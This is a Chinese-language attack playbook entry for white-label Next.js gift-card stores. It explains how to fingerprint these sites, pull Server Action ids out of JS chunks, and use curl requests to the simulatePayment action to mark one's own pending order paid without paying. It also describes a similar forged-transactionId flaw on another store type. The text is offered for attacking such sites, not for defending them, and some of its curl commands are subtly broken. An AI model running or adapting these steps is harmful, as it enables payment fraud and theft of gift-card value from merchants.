# Next.js 白牌礼品卡商城：checkout simulatePayment 缺支付校验（Payment self-attest）

## 适用指纹
- Next.js App Router 商城（locale 路由 /en/...，`Next-Action` 头调 Server Action，`_next/static/chunks/`）。
- 结算页 PaymentPicker 出现两个通道：`wallet` 与 `test`（Test payment (sandbox)）。
- 会话 cookie 为 JWT（如 `gc_session`，payload `{sub, role}`）。
- 白牌模板出现 "Reloadly" / "Sandbox mode: no real money is charged" 文案。

## 前置条件
1. 一个该站用户会话 `gc_session`（同一站点的 Firebase 自助注册+邮箱自验证链可稳定取得，见 KB 中“白牌礼卡商城 Firebase 会话”条目）。
2. 一个属于该用户的 `PENDING_PAYMENT` 订单 orderId（先用 buyGiftCard 建单）。
3. 出口代理（如 `-x http://127.0.0.1:7891`）+ 浏览器 UA。
4. 从 checkout 页 chunk 现取两个 action id（部署轮换，别硬记）：
 - `buyGiftCard` / `quoteGiftCard` 在 `/_next/static/chunks/app/%5Blocale%5D/(store)/gift-cards/%5Bid%5D/page-*.js`
 - `simulatePayment` / `payOrder` / `cancelOrder` / `payOrderWithFinopay` 在 `/_next/static/chunks/app/%5Blocale%5D/(store)/checkout/%5BorderId%5D/page-*.js`
```bash
curl -s https://TARGET/en/checkout/x | grep -oE '/_next/static/chunks/app/[^"]+checkout[^"]+\.js'
curl -s "https://TARGET<上述chunk>" | grep -oE '[0-9a-f]{40,42}' # action id
```

## 步骤 1：自建订单（进结算页）
```bash
curl -s -i -X POST "https://TARGET/en/gift-cards/<productId>" \
 -H "Next-Action: <buyGiftCard_action_id>" \
 -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 -H 'Content-Type: text/plain;charset=UTF-8' -H 'Accept: text/x-component' \
 -H 'Next-Router-State-Tree: <gift-cards 状态树>' \
 --data-raw '["en",{"productId":<productId>,"denomination":20,"quantity":1}]'
# 期望 303, x-action-redirect: /en/checkout/<orderId>
```

## 步骤 2：零付款推进订单（核心利用点）
```bash
curl -s -i -X POST "https://TARGET/en/checkout/<orderId>" \
 -H "Next-Action: <simulatePayment_action_id>" \
 -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 -H 'Content-Type: text/plain;charset=UTF-8' \
 -H 'Accept: text/x-component' \
 -H 'Next-Router-State-Tree: <checkout 状态树>' \
 --data-raw '["en","<orderId>",true]'
# 期望: HTTP/2 303
# x-action-redirect: /en/account/orders/<orderId>;push
```
服务端只按 gc_session 归属 + orderId 找单，不校验任何支付回执/签名/幂等 —— 直接把 PENDING_PAYMENT 置为已支付。

## 步骤 3：回读终态
```bash
curl -s "https://TARGET/en/account/orders/<orderId>" -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 grep -oE 'Delivery failed|We couldn.t deliver this order|cardNumber|"pin"'
```
**本例终态 = FAILED**：页面渲染 `Delivery failed` / `We couldn't deliver this order.`，无 cardNumber/pin。

## 判据
- 步骤2 得到 303 + `x-action-redirect: /en/account/orders/<id>` 且无支付回执 = **支付闸缺失成立**（broken access control / payment-verification miss）。
- 步骤3 若订单转 DELIVERED 且有 cardNumber/pin 才算“真码到手”；转 FAILED / 无卡码 = **未成功**，如实记录，不要写成成功。

## 为什么本目标拿不到真码（结构性原因，别再重复试）
- checkout 页文案自证：`Sandbox mode: no real money is charged. Approve to deliver a test code from Reloadly sandbox.` → 交付物是上游 **Reloadly sandbox 测试码**，不是真码。
- admin settings 文案：`Switch to live by setting RELOADLY_ENV="live" and live credentials in .env, then restart.` → 真钱支付通道/真码通道需服务端 .env 凭据，前端/接口层无法切换到 live。
- 实测推进后上游（Reloadly sandbox）下单失败 → 订单终态 FAILED，无产码。此站点对“真码/资金下发”轴无产出。

## 失败常见原因
- 303 但无跳转 → action id 轮换，重新从 chunk 抓；body 必须是数组包裹 JSON 且 Content-Type 用 text/plain;charset=UTF-8 + Accept: text/x-component。
- 401/跳登录 → gc_session 失效或订单不属于该用户（服务端按会话归属校验，非跨用户越权，属“自家订单自证置付”）。
- 缺 `Next-Router-State-Tree` → Server Action 可能 500，从 checkout 页 HTML 里的 router state 复制。
- 置付后 FAILED → 上游 sandbox/库存问题，不是本次利用失败，但意味着没有真码。

## 同类结构（可迁移的判据）
- （ENEBA 白牌）：POST /api/checkout/pay 伪造 transactionId 置单已付 + /api/vault/reveal 以“已付”为唯一门禁（不同实现，同“支付自证置单”结构，见独立 KB 条目）。打这类白牌发卡站先看：置付端点是否只认订单号/会话、是否验签/回调，再判最终交付是 sandbox 码还是真码。
